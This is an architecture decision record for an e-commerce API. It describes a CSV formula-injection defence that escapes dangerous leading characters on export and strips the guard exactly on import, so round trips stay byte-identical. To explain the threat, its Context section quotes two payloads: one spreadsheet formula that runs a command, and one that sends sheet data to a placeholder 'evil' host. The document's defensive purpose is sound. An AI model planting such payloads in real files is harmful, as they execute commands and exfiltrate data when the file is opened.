# 0030 — Formula-injection escaping on export is paired with an exact inverse strip on import

- **Status:** Accepted
- **Date:** 2026-08-12
- **Traceability:** csv design outcome **V6**; `e-commerce-api/importer/scanner.go:160–203`; `e-commerce-api/exporter/writer.go:62–80`; EXP-T02

## Context

A CSV cell beginning with `=`, `+`, `-`, `@`, a tab or a carriage return is
executed as a formula when the file is opened in Excel, LibreOffice or Google
Sheets. `=cmd|'/c calc'!A1` runs a command and
`=HYPERLINK("https://evil/?d="&A2)` exfiltrates the sheet — both on open,
**outside any browser sandbox**. No CSP, no `nosniff` and no output encoding
helps, because the vulnerable renderer is not a browser. The file has to be safe
as a file.

The standard mitigation is to prefix such cells with an apostrophe on export.
Applied on its own, it is a **data-corruption bug**: export → import → export
now produces a different file every time, apostrophes accumulate, and a product
name a user genuinely typed as `-Sale item` comes back as `'-Sale item`. EXP-T02
requires the round trip to stay byte-identical.

## Decision

Ship **both halves**, as exact inverses, in one file next to each other:

- **`EscapeFormula`** (write half) — used by the export writer for **every cell**
  and by the error-report writer. A cell starting with a dangerous lead gets an
  apostrophe. A cell already starting with an apostrophe *followed by* a
  dangerous lead **or another apostrophe** gets a second one.
- **`StripFormulaGuard`** (read half) — applied to every cell on import, before
  validation, including the header row.

The invariant is stated in the code and is the reason both exist:

```
StripFormulaGuard(EscapeFormula(s)) == s   for every s
```

The `ambiguousLead` helper is what makes it hold at the boundary. Without
treating a leading apostrophe as itself ambiguous, `'=1` (a value the user
typed) would escape to `'=1`, strip back to `=1`, and the user's apostrophe
would be eaten.

Escaping is applied at the **serialisation boundary only**. Nothing is stored
escaped; the database holds exactly what the user entered.

## Alternatives considered

- **Escape on export, do nothing on import** (the common implementation).
  Rejected: it corrupts every round trip, which is precisely what EXP-T02
  catches.
- **Reject dangerous values at write time.** Rejected: `-Sale item` and `+VAT`
  are legitimate product names, and the danger is a property of the *file format*,
  not of the data.
- **Store values pre-escaped.** Rejected: it pushes a CSV concern into every
  other consumer — the API, the web UI, search — and makes the database's
  contents depend on an export format.
- **Quote every field.** Rejected: quoting does not disarm the formula; the
  spreadsheet strips the quotes and evaluates the contents.

## Consequences

- Round trips are byte-identical, and EXP-T02 asserts it.
- The two functions must be changed **together**. `dangerLead` and
  `ambiguousLead` are shared by both, which is what keeps them inverse by
  construction rather than by review — adding a character to `dangerLead` updates
  both halves at once.
- The error-report writer uses the same escape. An error report quotes user data
  back, and it is the file most likely to be opened directly in a spreadsheet.
- Any **new** export surface (a future PDF, XLSX or a different report) must
  decide its own escaping. This decision covers CSV only, and `EscapeFormula`
  lives in `importer` — imported by `exporter` — precisely so there is one
  definition rather than two that can drift.
